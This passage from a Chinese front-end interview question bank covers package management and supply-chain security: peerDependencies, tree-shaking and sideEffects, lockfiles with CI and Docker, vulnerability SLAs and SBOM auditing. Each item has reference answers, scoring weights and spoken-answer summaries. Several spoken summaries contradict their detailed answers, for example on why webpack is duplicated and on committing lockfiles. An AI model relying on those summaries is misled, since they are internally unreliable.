- 能解释插件与宿主共享 React 版本的机制（25%）
- 能给出微前端、alias、独立产物等多版本隔离方案（30%）
- 能提出工具和流程保障（20%）

**常见错误**：

- 把 react 写进组件库的 dependencies：宿主项目出现两个 React 实例，Hooks 报 `Invalid hook call`，Context 跨库传不下去。
- peer 范围写精确版本（`"react": "18.2.0"`），宿主任何 minor 升级都触发安装冲突警告。
- 用 webpack alias 让同一页面同一渲染树里两个模块各用一个 React 版本——单例约束被破坏，运行时随机崩。
- 组件库发版不做 peer 矩阵测试，新版 React 的 StrictMode/并发特性差异到业务方才暴露。


**延伸追问**：
- npm 7+ 默认安装 peerDependencies，这对组件库发布有什么影响？
- 如果插件 A 要求 React >=17，插件 B 要求 React >=18，业务项目该如何处理？

**参考资源**：
- [npm Docs - peerDependencies](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#peerdependencies)
- [pnpm - How peers are resolved](https://pnpm.io/how-peers-are-resolved)
- [manypkg](https://github.com/Thinkmill/manypkg)

**口头回答版**：
> 组件库不能把 React 放进 dependencies，要放 peerDependencies，并用 peerDependenciesMeta 标记可选。插件也是一样，都依赖宿主项目的 React。业务方统一装一个版本，组件库和插件共用。如果必须多版本共存，可以用微前端隔离，或者用 alias 让独立渲染树引用特定版本。CI 里要检查没有重复 React，可用 manypkg 做版本一致性校验。

---

<a id="FB-23-CP-A-001"></a>
### FB-23-CP-A-001：前端多团队如何建立依赖治理体系？

**题型**：综合开放题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：团队协作、治理体系
**出现频率**：高频
**预计回答时长**：5-7 分钟

**题目描述**：
公司有多个前端团队，各自维护独立仓库或 Monorepo，经常出现依赖版本不一致、重复造轮子、引入高风险包、lockfile 冲突频发等问题。作为技术负责人，你会如何建立一套可持续的依赖治理体系？

**参考答案**：

多团队治理的关键不是"管得严"，而是"默认路径就是正确路径"：规范写成工具与门禁，让守规矩的成本低于绕开的成本。

### 四层体系

```text
规范层：依赖管理规范（分类、禁入清单、升级流程）
  ↓
工具层：共享配置包 + 扫描工具 + CI 门禁
  ↓
流程层：新增审批 + 漏洞 SLA + lockfile 纪律
  ↓
组织层：治理小组 + 核心依赖 owner + 度量复盘
```

### 规范层

- 统一包管理器与版本（如 pnpm 9.x，`packageManager` 字段 + Corepack 强制）。
- 明确依赖分类纪律（dependencies/devDependencies/peerDependencies 各放什么）、禁引清单（未审计的带 postinstall 包、明确不再维护的包）。
- lockfile 纪律：必须提交、禁止手改、CI 严格模式安装。

### 工具层

- 共享配置即代码：`@company/eslint-config`、`@company/tsconfig`、统一 `.npmrc` 模板，版本化分发。
- 自动化检查进 CI：depcheck/knip（幽灵与冗余依赖）、audit/Snyk（CVE）、license-checker/`pnpm licenses list`（许可证）、Socket（行为风险与 typosquatting）。
- 自动升级：Renovate 统一提 PR，核心依赖（React/Vue/TypeScript）按 group 合并升级，避免各团队版本碎片化。

### 流程层

- 新增依赖：轻量审批单（用途、替代品对比、许可证、维护状态），高危特征自动升级给安全团队；审批要限时速率（如 2 个工作日内默认通过），否则业务一定绕开。
- 漏洞 SLA 分级：critical 24h-7d、high 30d、moderate 90d，配合漏洞看板每周过。
- lockfile 冲突：一律用包管理器重新生成 + 全量测试，禁止手工编辑。

### 组织层

- 治理小组由各团队代表组成，避免"平台组拍脑袋、业务团队抵触"。
- 每个核心依赖指定 owner，对升级窗口和 breaking change 沟通负责。
- 度量少量关键指标：依赖总数、重复版本数、超期未修漏洞数、lockfile 冲突次数，季度复盘并清理僵尸依赖；常用功能沉淀内部公共库，消灭重复造轮子。


**评分维度**：
- 能构建规范、工具、流程、组织四层治理体系（35%）
- 能给出具体的扫描工具和 CI 门禁方案（30%）
- 能说明新增审批、漏洞 SLA、lockfile 处理等流程（25%）
- 能提出可量化的治理指标（10%）

**常见错误**：

- 治理等于发规范文档：没有 lint 规则和 CI 门禁，三个月后无人遵守，规范反而损害治理权威。
- 一刀切"禁止新增任何依赖"或审批周期按周计，业务方为赶进度直接 copy 源码进仓库，形成更糟的不可治理形态。
- 核心依赖没有 owner：React 大版本升级永远"等等再说"，技术债滚到非迁不可时成本翻倍。
- 指标设计贪多求全：几十个看板没人看，最后退化成只看漏洞数量一个数。


**延伸追问**：
- 如何说服业务团队接受“新增依赖必须审批”的流程？
- 当不同团队对同一个核心依赖版本有分歧时，治理小组应如何决策？

**参考资源**：
- [Renovate](https://docs.renovatebot.com/)
- [OpenSSF Scorecard](https://github.com/ossf/scorecard)
- [npm Docs - Security best practices](https://docs.npmjs.com/security)

**口头回答版**：
> 依赖治理要分规范、工具、流程、组织四层。规范层定包管理器、依赖分类、禁止引入的包；工具层用共享配置、depcheck、audit、license-checker、Renovate 做扫描和自动升级；流程层新增依赖要审批，漏洞要有 SLA，lockfile 冲突要工具重新生成；组织层成立治理小组，指定核心依赖 owner，定期复盘指标。关键是工具驱动，不能只发文档。

---

<a id="FB-23-CA-A-001"></a>
### FB-23-CA-A-001：分析以下 tree-shaking / sideEffects 相关代码的输出与原因

**题型**：代码分析题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：死代码消除、node_modules
**出现频率**：高频
**预计回答时长**：5-7 分钟

**题目描述**：
某组件库 `package.json` 配置如下：

~~~json
{
  "name": "@co/ui",
  "sideEffects": ["*.css", "*.less"],
  "main": "dist/index.js",
  "module": "dist/index.esm.js"
}
~~~

组件库源码：

~~~js
// src/index.js
export { Button } from "./Button";
export { Modal } from "./Modal";

// src/Button.js
import "./button.css";
console.log("Button side effect");
export const Button = () => <button>Click</button>;

// src/Modal.js
console.log("Modal side effect");
export const Modal = () => <dialog>Open</dialog>;
~~~

业务项目只使用 `import { Button } from "@co/ui"`。在 webpack 生产构建中，请分析：
1. `Modal` 是否会被 tree-shaking 移除？
2. 两条 `console.log` 是否会出现在最终产物中？为什么？
3. 如果 `sideEffects` 设为 `false`，`button.css` 是否会被打包？

**参考答案**：

### 逐问分析

1. Modal 是否被移除：会。生产模式下 webpack 开启 `usedExports`，`Modal` 导出未被任何模块引用；同时 `sideEffects` 数组只声明了 `*.css`/`*.less`，`Modal.js` 不在其中，整个模块被判定为"无副作用 + 导出未使用"，webpack 连模块带顶层语句一起跳过，`Modal` 不会出现在产物中。
2. 两条 console.log 的去留：
   - `Button side effect` 保留。`Button.js` 顶层有 `import "./button.css"`，而 `button.css` 命中 `sideEffects: ["*.css"]`，该导入被标记为有副作用，整个 `Button.js` 模块不可删除，其顶层 `console.log` 随之保留。
   - `Modal side effect` 移除。`Modal` 未被使用且模块无副作用，webpack 连顶层表达式一起摇掉——"写了 console.log"救不了它。
3. `sideEffects: false` 时 button.css 的去留：会被摇掉。`false` 声明包内所有文件无副作用，`import "./button.css"` 这类纯副作用导入被视为可安全删除，按钮功能正常但样式丢失——这是组件库发布事故的高发点。

### 原理归纳

- tree-shaking 依赖两个条件：ESM 静态结构（`module` 字段指向 ESM 产物）+ 正确的 `sideEffects` 标注；CJS 产物（只有 `main`）webpack 基本摇不动。
- `sideEffects` 的作用域是"文件级"：命中的文件保留副作用，未命中的文件在导出未使用时可整体删除。
- barrel file（index 全量 re-export）本身不是问题，前提是 sideEffects 标注准确；标注错误时 barrel file 会放大损失：要么整库被打进来，要么误删有副作用的模块。

### 最佳实践

- 库同时发布 ESM（`module`/`exports`）与 CJS，sideEffects 精确列出 CSS、polyfill、自注册模块。
- 源码顶层不写 `console.log` 等调试语句——它们在有副作用的模块里会原样进业务方产物。
- 用 `webpack-bundle-analyzer` 在业务侧做"只 import Button"的冒烟验证，确认 Modal 与未使用模块确实被摇掉。


**评分维度**：
- 能正确判断 Modal 是否被移除（25%）
- 能解释两条 console.log 的保留/移除原因（35%）
- 能说明 sideEffects 对 CSS 的影响（25%）
- 能给出库发布的最佳实践（15%）

**常见错误**：

- 以为 `sideEffects: false` 只影响未使用的导出：它同样会让 `import "./button.css"` 这类纯副作用导入被删除，功能正常、样式全丢。
- 以为模块里写了顶层 `console.log` 就一定能保留：模块导出未使用且无副作用标注时，顶层语句会被一起摇掉。
- 库只发 CJS 产物（无 `module` 字段）却指望 tree-shaking 生效：webpack 对 CJS 的静态分析能力极弱，基本全量打包。
- 把含全局副作用的文件（polyfill、样式、自注册逻辑）漏出 sideEffects 数组，被误删后线上功能静默缺失，且本地开发（dev 模式不摇树）完全发现不了。


**延伸追问**：
- `package.json` 的 `exports` 字段如何影响 tree-shaking 和产物选择？
- 如果组件库使用 barrel file（index.js 集中导出），会对 tree-shaking 产生什么影响？

**参考资源**：
- [webpack - Tree Shaking](https://webpack.js.org/guides/tree-shaking/)
- [webpack - sideEffects](https://webpack.js.org/guides/tree-shaking/#mark-the-file-as-side-effect-free)
- [rollup - Tree Shaking](https://rollupjs.org/tutorial/#tree-shaking)

**口头回答版**：
> Modal 会被移除，因为没被使用。Button 的 console.log 会保留，因为 Button.js 导入了 CSS，而 sideEffects 声明了 *.css 有副作用，整个模块不能删。Modal 的 console.log 会被移除，因为 Modal 没被用且模块没副作用。如果 sideEffects 是 false，button.css 可能也被当成无副作用移除掉，样式就丢了。所以 sideEffects 要精确声明 CSS 这些真正有副作用的文件。

---

<a id="FB-23-EN-P-021"></a>
### FB-23-EN-P-021：React/Vue 组件库作为宿主依赖项目，如何管理 package-lock.json 与 peerDependencies？

**题型**：工程化题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：宿主依赖、package-lock.json
**出现频率**：低频
**预计回答时长**：7-10 分钟

**题目描述**：
团队维护一个 React 组件库，既要在本地开发时安装 React 进行测试，又要避免发布时把 React 打包进产物或作为传递依赖。请说明：
1. `peerDependencies`、`devDependencies`、`dependencies` 应如何搭配？
2. 组件库是否需要提交 `package-lock.json`？为什么？
3. 在 CI 和本地开发中，分别应使用什么安装策略？

**参考答案**：

### 1. peer / dev / dependencies 的搭配

```json
{
  "peerDependencies": {
    "react": ">=16.8.0 <19.0.0",
    "react-dom": ">=16.8.0 <19.0.0"
  },
  "peerDependenciesMeta": {
    "react-dom": { "optional": true }
  },
  "devDependencies": {
    "react": "^18.2.0",
    "react-dom": "^18.2.0"
  }
}
```

- `peerDependencies`：声明"宿主必须提供 React，组件库与宿主共享同一实例"。React 进 `dependencies` 是组件库最经典的事故来源——宿主会同时存在两份 React，Hooks 直接报 `Invalid hook call`。
- `devDependencies`：本地跑 Storybook/单测必须有一份真实 React，但它只存在于开发期，不随发布传递。
- 注意 npm 7+ 会在宿主安装时自动安装 peerDependencies 并做版本检查，范围写太窄（如精确版本）会让宿主升级受阻。

### 2. 组件库要不要提交 package-lock.json

npm 安装一个库时**完全忽略库自带的 lockfile**——消费者只用自己的 lockfile。因此存在两种合理流派：

- 不提交派：库的 lockfile 对消费者无效；且 CI 应覆盖 peer 范围内多个 React 版本，锁定单一版本反而让测试环境失真。
- 提交派（当前更常见）：保证库自身 CI 的可复现性，贡献者环境一致；同时用矩阵测试覆盖 peer 范围。lockfile 锁的是"开发环境"，不是"支持范围"。

关键是理解：提不提交影响的都是库自己的开发/CI，绝不影响消费者。例外是库仓库里的示例应用/文档站，它们是"应用"，应各自提交 lockfile。

### 3. CI 与本地安装策略

- 本地：`pnpm install` 正常解析，devDependencies 提供测试用 React。
- CI 分两层：
  - 基准层：`--frozen-lockfile`（若提交 lockfile）保证日常检查可复现。
  - 矩阵层：对 peer 范围内的每个 React major（16/17/18）临时改写版本安装并跑全量测试，不用 frozen 模式——这一层防的是"只在最新版上绿"。
- 发布前：`npm pack` 检查最终 package.json（React 只在 peerDependencies 中）、检查产物没有误打包 React 源码，再做一次"装到空项目"的冒烟。


**评分维度**：
- 能正确搭配 peer/dev/dependencies（35%）
- 能解释库项目不提交 package-lock.json 的原因及例外（25%）
- 能说明 CI 矩阵测试与本地安装策略（25%）
- 能给出发布前检查清单（15%）

**常见错误**：

- 把 React 同时写进 dependencies 和 peerDependencies：语义冲突，dependencies 优先生效，宿主照样拿到两份 React。
- 以为"库提交了 lockfile，消费者环境就能复现"：npm 装库时完全无视库自带的 lockfile，它只是开发环境快照。
- CI 只用 frozen lockfile 测一个 React 版本，peer 范围内老版本的回归缺陷到业务方升级时才爆。
- devDependencies 里不放 React，新同事 clone 下来跑 Storybook 直接报模块缺失，排查半天才发现要自己装。


**延伸追问**：
- npm 7+ 默认安装 peerDependencies，对组件库测试有什么影响？
- 如果组件库同时支持 React 和 Vue，peerDependencies 应如何声明？

**参考资源**：
- [npm Docs - peerDependencies](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#peerdependencies)
- [npm Docs - package-lock.json](https://docs.npmjs.com/cli/v10/configuring-npm/package-lock-json)
- [Semantic Versioning for TypeScript Types](https://www.semver-ts.org/)

**口头回答版**：
> 组件库要把 React 放在 peerDependencies，devDependencies 里也放一个用于本地测试，但发布时不传递。库项目一般不建议提交 package-lock.json，因为消费者用自己的 lockfile，而且库要在 CI 里矩阵测试多个 React 版本。本地用 pnpm install，CI 里对 react@16/17/18/19 分别跑测试。发布前用 npm pack 检查 package.json，确保没有误把 React 放 dependencies，也没有把 React 打进产物。

---

<a id="FB-23-SE-P-022"></a>
### FB-23-SE-P-022：如何建立第三方依赖的漏洞修复 SLA 与版本维护策略？

**题型**：安全题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：SLA、安全漏洞
**出现频率**：高频
**预计回答时长**：7-10 分钟

**题目描述**：
团队使用的第三方依赖数量庞大，安全团队要求对已知 CVE 建立修复时效。请说明：
1. 如何根据漏洞等级（critical/high/moderate/low）制定 SLA？
2. 修复流程中如何权衡“立即升级”与“稳定性风险”？
3. 对长期无维护或无法升级的依赖，有哪些风险缓释手段？

**参考答案**：

SLA 的本质是风险分级调度：让真正危险的漏洞被最快处理，同时承认工程现实——不是所有 CVE 都值得立刻升 major。

### 1. 按等级制定 SLA

| 等级 | 修复时效 | 动作要求 |
|------|---------|---------|
| critical（有公开利用/可达） | 24-72 小时 | 立即评估；可先缓解（下线功能、WAF 规则、回滚版本）再正式修复 |
| high | 7-30 天 | 专项 PR 优先排期 |
| moderate | 30-90 天 | 纳入常规迭代 |
| low | 接受风险或 180 天 | 登记风险台账，季度复核 |

两个修正项：面向互联网的核心应用收紧一档，内部工具放宽一档；漏洞若**不可达**（项目代码根本调不到漏洞函数），可降级处理并记录依据——reachability analysis 能砍掉大半无效升级。

### 2. 修复流程：升级 vs 稳定性的权衡

1. 确认：用 `npm audit`/Snyk/OSV 定位漏洞版本区间与引入路径（`pnpm why <pkg>`），判断是否传递依赖。
2. 评估：修复版本的 breaking change 面；核心框架（React/Vue/webpack）升级必须走灰度。
3. 选择修复方式（按风险从低到高）：
   - 补丁/minor 升级：首选。
   - 传递依赖用 `pnpm.overrides`/`npm overrides`/`yarn resolutions` 强压到安全版本，不动直接依赖。
   - 官方未发版：`patch-package` 临时打补丁并跟踪上游 issue。
   - 长期无修复：替换为活跃替代库，或 fork 到企业内自维护。
4. 验证发布：全量测试 + 性能基线 + 灰度观察，修复 PR 与业务变更隔离，出问题可独立回滚。

### 3. 无法升级依赖的风险缓释

- 替换：用维护活跃的等价库（如 moment → dayjs）。
- fork 自维护：仅对关键且体量可控的依赖，明确维护责任人，避免 fork 坟场。
- 运行时隔离：高风险依赖放入沙箱 iframe/Web Worker/独立服务，限制其能触碰的 API 与网络。
- 应用层补偿：漏洞若源于输入处理（如原型链污染、ReDoS），在边界加强输入校验与超时控制，作为正式修复前的挡板。

### 度量

漏洞 MTTR、SLA 达标率、复发率、误报豁免占比；每月复盘并清理"长期挂起"条目——挂起本身也要有过期机制。


**评分维度**：
- 能给出按漏洞等级的 SLA（25%）
- 能描述确认、评估、修复、验证的完整流程（30%）
- 能提出替换、fork、隔离、网络限制等缓释手段（25%）
- 能说明工具与度量指标（20%）

**常见错误**：

- 所有 CVE 一刀切要求 24 小时修复：团队被低危漏洞淹没，真正 critical 的反而排不上。
- 不做可达性分析就升级：漏洞函数不在调用链上，白冒 breaking change 风险还占用发布窗口。
- 对停更依赖只在台账里登记"已知风险"然后无限挂起：必须有替换/fork/隔离的截止动作。
- 修复 PR 与业务需求混提，漏洞修复引发回归时无法独立回滚，被迫带着漏洞上线。


**延伸追问**：
- 如果官方补丁迟迟未发布，你会选择临时 fork 还是使用 patch-package？
- 如何向业务方解释某个 high 级 CVE 需要暂停功能上线来修复？

**参考资源**：
- [npm Docs - npm audit](https://docs.npmjs.com/cli/v10/commands/npm-audit)
- [OSV](https://osv.dev/)
- [Snyk - Vulnerability remediation](https://docs.snyk.io/manage-risk/prioritize-issues-for-fixing)

**口头回答版**：
> 漏洞 SLA 可以按 critical 7 天、high 30 天、moderate 90 天、low 180 天来制定。修复前先确认漏洞是否可达，评估升级版本的 breaking change。优先打补丁或 minor 升级，不行就用 overrides 强制子依赖升级，再不行就 patch-package 或 fork 自维护。对无法修复的要做隔离、网络限制或应用层校验。用 Dependabot、Snyk 自动提 PR，建立看板跟踪 MTTR。

---

<a id="FB-23-SD-P-001"></a>
### FB-23-SD-P-001：如何为 yarn 项目设计 SBOM（软件物料清单）生成与合规审计系统？

**题型**：系统设计题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：yarn、软件物料清单
**出现频率**：中频
**预计回答时长**：7-10 分钟

**题目描述**：
团队使用 yarn Classic/Berry 管理依赖，安全团队要求每个发布产物都附带 SBOM，并支持许可证与 CVE 审计。请设计一套 SBOM 生成与合规审计系统。

**参考答案**：

系统设计抓住两条主线：SBOM 的"生成-存储-检索"链路，和"许可证 + CVE"双引擎的审计与门禁。

### 整体架构

```text
yarn.lock / .pnp.cjs
   │
   ▼
SBOM 生成器（cdxgen / syft / trivy，CI 内执行）
   │
   ▼
SBOM 仓库（对象存储 + 版本索引数据库）
   │
   ▼
审计引擎
 ├── 许可证检查（SPDX 解析 + 企业策略）
 ├── CVE 扫描（OSV / NVD / Grype）
 └── 策略门禁（阻断 / 审批 / 豁免）
   │
   ▼
报告与告警（CI 评论、安全看板、SIEM）
```

### SBOM 生成：两种 yarn 形态的差异

- yarn Classic：解析 `yarn.lock` 即可还原完整依赖树（含传递依赖与版本），也可结合 node_modules 补充 LICENSE 文件信息。
- yarn Berry PnP：**没有 node_modules**，一切"遍历 node_modules 读 package.json"的工具全部失效；必须解析 `yarn.lock`（Berry 格式含 `resolution`、`checksum`）或 `.pnp.cjs` 的映射表。cdxgen/syft 对 Berry 支持较好，选型时要在 POC 里验证。
- 输出格式：安全关联场景选 CycloneDX（生态与漏洞工具联动好），合规交付场景选 SPDX。

### 合规审计引擎

- 许可证：SPDX 表达式解析（处理 `(MIT OR Apache-2.0)`）；策略分允许（MIT/Apache/BSD）、禁止（GPL-3.0/AGPL/UNKNOWN）、条件（LGPL/MPL 人工评估）三档。
- CVE：SBOM 组件批量比对 OSV/NVD，输出按等级 × 可达性排序的清单；支持豁免单（带过期时间）。
- 门禁：CI 中阻断 = 禁止许可证命中 或 critical/high 未豁免 CVE；其余生成报告放行。

### 与发布流程集成

- CI 发版阶段：`cdxgen -o bom.json` → 上传 SBOM 仓库并建立"产物版本 ↔ SBOM"映射 → 跑审计门禁。
- 历史 SBOM 定期重扫：新 CVE 披露时反查所有在役版本的影响面并主动告警——SBOM 不只是一次性交付物。
- 内部发布包也强制生成 SBOM 并写标准许可证字段，形成端到端可审计链路。


**评分维度**：
- 能说明 SBOM 生成系统架构（25%）
- 能处理 yarn Classic 与 yarn Berry 的差异（20%）
- 能给出许可证、CVE、策略门禁等审计方案（30%）
- 能说明与 CI 发布流程的集成（15%）
- 能提到 SPDX/CycloneDX 标准（10%）

**常见错误**：

- 拿遍历 node_modules 的工具去扫 yarn Berry PnP 项目：PnP 模式下根本没有 node_modules，扫出的 SBOM 是空的还以为"零依赖零风险"。
- SBOM 只收直接依赖：真实漏洞与 copyleft 问题绝大多数藏在传递依赖里，清单必须覆盖整棵依赖树。
- 只在发版那一刻生成 SBOM 然后归档不管：新 CVE 是每天都在披露的，历史 SBOM 不重扫就等于没有漏洞监控。
- 门禁只看许可证不看 CVE（或只看 CVE 不看许可证）：两类风险维度不同，缺一即不合规。


**延伸追问**：
- 如果 SBOM 显示某个间接依赖许可证冲突，如何在不影响业务的情况下处理？
- yarn Berry 的 `.pnp.cjs` 与 Classic 的 `yarn.lock` 在 SBOM 生成时各有什么优劣？

**参考资源**：
- [CycloneDX](https://cyclonedx.org/)
- [cdxgen](https://github.com/CycloneDX/cdxgen)
- [syft](https://github.com/anchore/syft)

**口头回答版**：
> 设计 SBOM 系统，要在每次构建时用 cdxgen、syft 或 trivy 从 yarn.lock 或 .pnp.cjs 生成 SPDX/CycloneDX 清单。然后存到 SBOM 仓库，做许可证检查、CVE 扫描和策略门禁。CI 里发版时自动生成 SBOM，随产物一起归档。yarn Classic 直接解析 lockfile 和 node_modules，yarn Berry 要解析 .pnp.cjs。历史 SBOM 也要定期重扫新漏洞。

---

<a id="FB-23-CP-P-024"></a>
### FB-23-CP-P-024：lockfile 如何与前端工具链（CI、Docker、Renovate）协同管理？

**题型**：综合开放题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：lockfile、工具链
**出现频率**：高频
**预计回答时长**：7-10 分钟

**题目描述**：
lockfile 不仅是安装快照，也是 CI 缓存、Docker 构建层缓存、自动化升级工具的关键输入。请结合实践经验，说明 lockfile 应如何与这些工具链协同管理。

**参考答案**：

lockfile 是三个系统的共同"事实源"：CI 用它保证可复现安装，Docker 用它切缓存层，Renovate 用它驱动升级 PR。协同的核心原则是 lockfile 只能由包管理器生成和修改，任何系统不得绕过。

### 与 CI 协同

- 严格安装：`npm ci` / `pnpm install --frozen-lockfile` / `yarn install --immutable`，CI 永不更新 lockfile；lockfile 与 package.json 不一致时让构建直接失败，而不是悄悄修好。
- 缓存：以 lockfile 哈希为缓存 key（如 GitHub Actions 的 `hashFiles('**/pnpm-lock.yaml')` 缓存 pnpm store）；lockfile 变更自动击穿旧缓存。
- 变更哨兵：PR 中 lockfile 行数/版本数激增时要求额外 reviewer；CI 校验 `resolved` 字段全部指向企业允许的 registry 域名。

### 与 Docker 协同

```dockerfile
COPY package.json pnpm-lock.yaml ./
RUN pnpm install --frozen-lockfile --prod
COPY . .
RUN pnpm build
```

- 先拷 package.json + lockfile 再 install，依赖不变时该层命中构建缓存；源码改动不再击穿依赖层。
- 反向错误：先 `COPY . .` 再 install，任何一行源码变更都会让依赖全量重装。
- 安全：构建阶段不挂 secrets（postinstall 脚本可能读取环境）；用 BuildKit secret mount 传 registry token；生产镜像只带 `--prod` 依赖。

### 与 Renovate/Dependabot 协同

- 分组策略：核心框架（React/Vue/TypeScript 生态）按 group 合并成一个 PR，避免每天几十个升级请求互相制造 lockfile 冲突。
- 节奏与分级：patch 级可自动合并（CI 全绿前提下），minor 人工 review，major 强制人工 + 迁移评估；带安装脚本或高风险标记的包自动指派安全团队。
- 冲突处理：开启自动 rebase（lockfile 冲突由 Renovate 重新生成而不是手工修）；长期未合并的 PR 自动关闭，防止陈旧分支持续冲突。

### 纪律

- lockfile 变更必须与触发它的 package.json 变更同 PR，禁止单独手改提交。
- 本地统一用 `packageManager` 字段声明的包管理器版本（Corepack 强制），避免不同成员生成不同格式的 lockfile。
- 定期 `pnpm dedupe`/`npm dedupe` 收敛重复版本，保持 lockfile 可读、缓存高效。


**评分维度**：
- 能说明 CI 中严格安装与缓存策略（30%）
- 能说明 Docker 分层缓存与安全注意事项（25%）
- 能说明 Renovate/Dependabot 的升级规则与冲突处理（25%）
- 能给出 lockfile 治理最佳实践（20%）

**常见错误**：

- CI 用 `npm install` 代替 `npm ci`：lockfile 在流水线里被悄悄改写，"本地好好的"与"线上装的树不同"同时成立。
- Dockerfile 先 `COPY . .` 再 install：每改一行源码依赖层缓存全部失效，镜像构建慢一倍还找不出原因。
- Renovate 不分组、不限频：升级 PR 洪水互相制造 lockfile 冲突，团队干脆批量关闭，安全补丁也被一起忽略。
- lockfile 冲突靠手工编辑解决：integrity 被改错、版本被指错都没有机器校验，必须用包管理器重新生成并跑全量测试。


**延伸追问**：
- 如果 Renovate PR 导致 lockfile 冲突，如何设计自动化的 rebase 策略？
- Docker 多阶段构建中，如何安全地运行需要 postinstall 脚本的原生模块？

**参考资源**：
- [GitHub Actions - Cache](https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/caching-dependencies-to-speed-up-workflows)
- [Renovate Docs](https://docs.renovatebot.com/)
- [Docker - Build cache](https://docs.docker.com/build/cache/)

**口头回答版**：
> lockfile 要跟 CI、Docker、Renovate 一起管。CI 里用 npm ci 或 pnpm install --frozen-lockfile，缓存键用 lockfile 的 hash。Docker 里先 COPY package.json 和 lockfile，install 完再 COPY 源码，这样缓存命中率高。Renovate 要分组核心依赖，避免 PR 爆炸，自动 rebase 冲突。lockfile 不能手动改，要用统一包管理器命令生成，定期 dedupe。

---

<a id="FB-23-CA-P-023"></a>
### FB-23-CA-P-023：分析以下插件依赖声明代码的输出与原因

**题型**：代码分析题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：插件、dependencies
**出现频率**：高频
**预计回答时长**：7-10 分钟

**题目描述**：
某 webpack loader 插件 `my-loader` 的 `package.json` 如下：

~~~json
{
  "name": "my-loader",
  "version": "1.0.0",
  "main": "index.js",
  "dependencies": {
    "webpack": "^5.0.0"
  }
}
~~~

业务项目 `app` 的 `package.json`：

~~~json
{
  "name": "app",
  "devDependencies": {
    "webpack": "^5.70.0",
    "my-loader": "^1.0.0"
  }
}
~~~

执行 `npm install`（npm 6）后，业务项目 node_modules 中 webpack 出现两个版本。请分析：
1. 为什么会出现两个 webpack 版本？
2. 正确的插件 package.json 应该怎么写？
3. npm 7+ 与 npm 6 在此场景下的行为差异是什么？

**参考答案**：

### 1. 为什么会出现两个 webpack 版本

先把机制讲准确：npm 6 的 hoisting 会尽量把满足所有约束的单一版本提升到顶层。本题中 `app` 要 `webpack@^5.70.0`，`my-loader` 要 `webpack@^5.0.0`——两个范围**重叠**，正常解析会只装一份最新的 5.x（如 5.90），同时满足两者，**并不会**出现两份 webpack。

真正出现两份的典型情况是范围**不重叠**：

- loader 把范围写死或过窄（如 `"webpack": "~5.0.0"`，只允许 5.0.x），顶层装 5.70 满足不了它，npm 6 会把 5.0.x 嵌套装进 `my-loader/node_modules/webpack`；
- 或者宿主停在 webpack 4，而 loader 声明 `^5.0.0`——一份 4.x 在顶层，一份 5.x 嵌套在 loader 下。

题目给定条件下若确实观察到两份，说明 loader 实际解析到了与顶层不兼容的版本。无论哪种情况，根因相同：**构建工具本体被当成了普通传递依赖**。两个 webpack 实例并存会导致 loader 上下文、`compiler`/`compilation` 对象跨实例传递时行为异常（`instanceof` 判断失败、插件系统紊乱、缓存失效）。

### 2. 正确的插件 package.json

```json
{
  "name": "my-loader",
  "peerDependencies": {
    "webpack": "^5.0.0"
  },
  "devDependencies": {
    "webpack": "^5.70.0"
  }
}
```

- `peerDependencies`：声明"我由宿主提供 webpack 并与之共享"，loader 上下文永远来自宿主那一份。
- `devDependencies`：本地开发与测试自用，不随发布传递。

### 3. npm 6 与 npm 7+ 的行为差异

- npm 6：peerDependencies 只警告不安装，缺失时 loader 运行时报 `Cannot find module 'webpack'`。
- npm 7+：默认自动安装 peerDependencies，且会主动检查冲突——宿主 webpack 版本不满足 peer 范围时直接 `ERESOLVE` 安装失败（可用 `--legacy-peer-deps` 回退旧行为）。也就是说 npm 7+ 把"声明错误"从运行时隐患提前成了安装期错误，这是好事。

### 验证与预防

- `npm ls webpack` 查看完整版本树；发布前 `npm pack` 检查 package.json 没有把 webpack 留在 dependencies。
- loader 文档明确支持的 webpack 版本矩阵，CI 按矩阵跑测试。


**评分维度**：
- 能解释两个 webpack 版本出现的原因（30%）
- 能给出正确的 peerDependencies 声明（30%）
- 能对比 npm 6 与 npm 7+ 的行为差异（25%）
- 能给出验证与最佳实践（15%）

**常见错误**：

- 认为"npm 会自动去重，webpack 放 dependencies 也没事"：只有版本范围重叠时才能去重，不重叠就静默装出两个实例。
- 在 dependencies 与 peerDependencies 里同时声明 webpack：dependencies 优先生效，peer 语义作废。
- 排查时只看顶层 `node_modules`，不跑 `npm ls webpack`：嵌套在 `my-loader/node_modules` 下的第二份实例完全看不见。
- 以为 npm 7+ 自动装 peer 就一劳永逸：版本不兼容时安装直接 ERESOLVE 失败，团队用 `--legacy-peer-deps` 绕过反而掩盖声明错误。


**延伸追问**：
- 如果业务项目同时使用了两个 major 版本的 webpack，loader 插件该如何兼容？
- `peerDependenciesMeta.optional` 在什么场景下使用？

**参考资源**：
- [npm Docs - peerDependencies](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#peerdependencies)
- [webpack - Writing a Loader](https://webpack.js.org/contribute/writing-a-loader/)
- [Node.js - peerDependencies](https://nodejs.org/en/blog/npm/peer-dependencies)

**口头回答版**：
> 因为 my-loader 把 webpack 放进了 dependencies，npm 6 会单独给它装一份 webpack，和业务项目的 webpack 版本不同，导致两个 webpack。正确做法是把 webpack 声明为 peerDependency，devDependencies 里放一个用于本地测试。npm 6 不会自动装 peer，只报警告；npm 7+ 默认会自动装 peer，版本冲突会报错。插件永远不该把 webpack 放 dependencies。

---

<a id="FB-23-CD-P-001"></a>
### FB-23-CD-P-001：手写一个解析依赖图中某包所有引入路径的工具函数

**题型**：手写代码题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：依赖解析、依赖管理
**出现频率**：中频
**预计回答时长**：7-10 分钟

**题目描述**：
